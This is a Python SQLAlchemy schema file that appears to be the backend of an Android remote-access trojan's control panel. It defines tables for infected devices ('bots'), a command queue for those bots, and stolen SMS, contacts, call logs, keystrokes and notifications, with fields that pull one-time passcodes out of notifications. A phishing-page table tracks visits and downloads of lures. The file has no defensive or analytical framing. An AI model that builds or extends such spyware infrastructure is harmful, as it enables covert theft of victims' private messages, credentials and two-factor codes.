from sqlalchemy import create_engine, Column, Integer, String, Text, DateTime, Boolean, Float
from sqlalchemy.ext.declarative import declarative_base
from sqlalchemy.orm import sessionmaker
import datetime

SQLALCHEMY_DATABASE_URL = "sqlite:////app/data/verrat.db"

engine = create_engine(
    SQLALCHEMY_DATABASE_URL,
    connect_args={"check_same_thread": False}
)
SessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)
Base = declarative_base()


class Device(Base):
    __tablename__ = "devices"
    id          = Column(Integer, primary_key=True, index=True)
    bot_id      = Column(String, unique=True, index=True)
    model       = Column(String)
    manufacturer= Column(String)
    version     = Column(String)
    android_id  = Column(String)
    ip          = Column(String)
    battery     = Column(Integer, default=0)
    is_rooted   = Column(Boolean, default=False)
    is_online   = Column(Boolean, default=False)
    lat         = Column(Float, nullable=True)
    lng         = Column(Float, nullable=True)
    first_seen  = Column(DateTime, default=datetime.datetime.utcnow)
    last_seen   = Column(DateTime, default=datetime.datetime.utcnow)


class CommandQueue(Base):
    __tablename__ = "commands"
    id         = Column(Integer, primary_key=True)
    bot_id     = Column(String, index=True)
    cmd_type   = Column(String)
    payload    = Column(Text, default="{}")
    status     = Column(String, default="pending")  # pending/sent/acked
    created_at = Column(DateTime, default=datetime.datetime.utcnow)
    acked_at   = Column(DateTime, nullable=True)


class SmsRecord(Base):
    __tablename__ = "sms"
    id      = Column(Integer, primary_key=True)
    bot_id  = Column(String, index=True)
    address = Column(String)
    body    = Column(Text)
    date    = Column(String)
    type    = Column(String)


class ContactRecord(Base):
    __tablename__ = "contacts"
    id     = Column(Integer, primary_key=True)
    bot_id = Column(String, index=True)
    name   = Column(String)
    phone  = Column(String)


class CallRecord(Base):
    __tablename__ = "calls"
    id       = Column(Integer, primary_key=True)
    bot_id   = Column(String, index=True)
    number   = Column(String)
    name     = Column(String)
    duration = Column(Integer)
    type     = Column(String)
    date     = Column(String)


class KeylogRecord(Base):
    __tablename__ = "keylogs"
    id        = Column(Integer, primary_key=True)
    bot_id    = Column(String, index=True)
    app_name  = Column(String)
    text      = Column(Text)
    timestamp = Column(DateTime, default=datetime.datetime.utcnow)


class NotifRecord(Base):
    __tablename__ = "notifications"
    id        = Column(Integer, primary_key=True)
    bot_id    = Column(String, index=True)
    app       = Column(String)
    title     = Column(String)
    body      = Column(Text)
    is_otp    = Column(Boolean, default=False)
    otp_code  = Column(String, nullable=True)
    timestamp = Column(DateTime, default=datetime.datetime.utcnow)


class PhishingPage(Base):
    __tablename__ = "phishing_pages"
    id        = Column(Integer, primary_key=True)
    slug      = Column(String, unique=True, index=True)
    template  = Column(String)
    title     = Column(String)
    visits    = Column(Integer, default=0)
    downloads = Column(Integer, default=0)
    created_at= Column(DateTime, default=datetime.datetime.utcnow)


class AuditLog(Base):
    __tablename__ = "audit"
    id        = Column(Integer, primary_key=True)
    user      = Column(String)
    action    = Column(String)
    detail    = Column(Text)
    timestamp = Column(DateTime, default=datetime.datetime.utcnow)


def get_db():
    db = SessionLocal()
    try:
        yield db
    finally:
        db.close()


def init_db():
    Base.metadata.create_all(bind=engine)
